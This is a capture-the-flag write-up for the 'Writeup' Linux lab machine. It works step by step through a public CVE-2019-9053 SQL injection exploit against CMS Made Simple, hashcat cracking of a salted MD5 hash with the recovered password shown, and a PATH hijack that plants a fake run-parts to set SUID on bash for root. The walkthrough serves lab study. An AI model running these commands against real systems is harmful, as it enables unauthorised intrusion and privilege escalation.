# Writeup

![Writeup](images/machine.jpg)

## Summary

| | |
|---|---|
| **OS** | Linux (Debian) |
| **Difficulty** | Easy |
| **IP** | 10.129.111.26 |
| **Date** | 2026-12-07 |

The web root hides a `/writeup/` directory (disclosed by `robots.txt`) running **CMS Made Simple 2.2.9.1**, which is affected by **CVE-2019-9053**, an unauthenticated time-based SQL injection. The public exploit extracts the `jkr` user's password salt and hash; cracking the salted MD5 with `hashcat` reveals the password and grants SSH access for the user flag. For root, `jkr` belongs to the `staff` group, which can write to `/usr/local/bin`. Monitoring with `pspy` shows that every SSH login triggers `root` running `run-parts` without an absolute path, so planting a malicious `run-parts` there and reconnecting executes code as root.

> **Attack path:** `robots.txt` → CMS Made Simple 2.2.9.1 → SQLi (CVE-2019-9053) → crack salted MD5 → SSH as `jkr` → `staff` group PATH hijack of `run-parts` on login → root

## Enumeration

```bash
nmap -sS --open -Pn -p- -T5 10.129.111.26
nmap -sVC -p 22,80 -T5 10.129.111.26
```

![nmap scan](images/nmap2.jpg)

| Port | Service | Version |
|------|---------|---------|
| 22 | SSH | OpenSSH 9.2p1 (Debian) |
| 80 | HTTP | Apache httpd 2.4.25 (Debian) |

The root page returns a placeholder ("Nothing here yet.") that is hand-crafted with a DoS-protection banner, but `nmap` flags a disallowed entry in `robots.txt`:

```
http://10.129.111.26/robots.txt
```

![robots.txt disallows /writeup/](images/web2.jpg)

The `/writeup/` path is a small static site. Its page source references **CMS Made Simple**, and the exact version is confirmed by reading the changelog shipped with the CMS:

```
http://10.129.111.26/writeup/doc/CHANGELOG.txt
```

![CMS Made Simple 2.2.9.1 changelog](images/web5.jpg)

This confirms **CMS Made Simple 2.2.9.1**.

## Exploitation / Foothold

### CVE-2019-9053 — unauthenticated SQL injection

`searchsploit` returns a matching exploit for CMS Made Simple `< 2.2.10`:

```bash
searchsploit cms made simple 2.2.9.1
searchsploit -m 46635
```

![searchsploit CVE-2019-9053](images/searchsploit1.jpg)

The exploit (`46635.py`) is written for Python 2, so it is converted with `2to3` before running:

```bash
2to3 -w 46635.py
python3 46635.py -u http://10.129.111.26/writeup --crack -w /usr/share/wordlists/rockyou.txt
```

The time-based injection dumps the user's credentials:

```
[+] Salt for password found: 5a599ef579066807
[+] Username found: jkr
[+] Email found: jkr@writeup.htb
[+] Password found: 62def4866937f08cc13bab43bb14e6f7
```

### Cracking the hash

The hash is a salted MD5 (`md5($salt.$pass)`), so it is cracked with `hashcat` mode `20`:

```bash
echo '62def4866937f08cc13bab43bb14e6f7:5a599ef579066807' > hash.txt
hashcat -a 0 -m 20 hash.txt /usr/share/wordlists/rockyou.txt
```

![hashcat cracks the salted MD5](images/hashcat.jpg)

The password is recovered as `raykayjay9`. These credentials work over SSH, giving the user flag:

```bash
ssh jkr@10.129.111.26
cat ~/user.txt
```

![SSH as jkr and user flag](images/ssh.jpg)

## Privilege Escalation

`sudo` is not installed, but enumerating group membership shows `jkr` is in the `staff` group:

```bash
id
find / -perm -4000 -type f 2>/dev/null
netstat -ntlp
```

![group and SUID enumeration](images/privesc1.jpg)

On Debian, members of `staff` can write to `/usr/local/bin` and `/usr/local/sbin`, which appear early in `root`'s `PATH`. Running `pspy` reveals what happens the moment a new SSH session is established:

![pspy shows root running run-parts on login](images/pspy32.jpg)

Each login triggers `root` executing `run-parts` (via the DHCP/MOTD hooks) **without an absolute path**, so a malicious `run-parts` placed in `/usr/local/bin` runs as root. A payload that SUIDs `bash` is planted, then a fresh SSH session triggers it:

```bash
echo -e '#!/bin/bash\n\nchmod u+s /bin/bash' > /usr/local/bin/run-parts
chmod +x /usr/local/bin/run-parts
# reconnect over SSH to trigger it as root
/bin/bash -p
```

With the SUID bit set, `bash -p` yields a root shell and the root flag:

![SUID bash root shell and root flag](images/root.jpg)

## Flags

| Flag | Location |
|------|----------|
| User | `/home/jkr/user.txt` |
| Root | `/root/root.txt` |

> Flag values are not published.

## Conclusion & Lessons Learned

- `robots.txt` is reconnaissance gold: a "disallowed" path is often the most interesting part of a site.
- Always fingerprint the exact CMS version — a shipped `CHANGELOG.txt` or version manifest turns a vague web app into a precise CVE match.
- Public exploits written for Python 2 can be revived quickly with `2to3` instead of being rewritten.
- Group membership matters as much as `sudo`: the `staff` group's write access to `/usr/local/bin` combined with a relative-path `run-parts` call is a classic **PATH hijacking** escalation. `pspy` is the right tool to catch root's scheduled/triggered commands without root access.
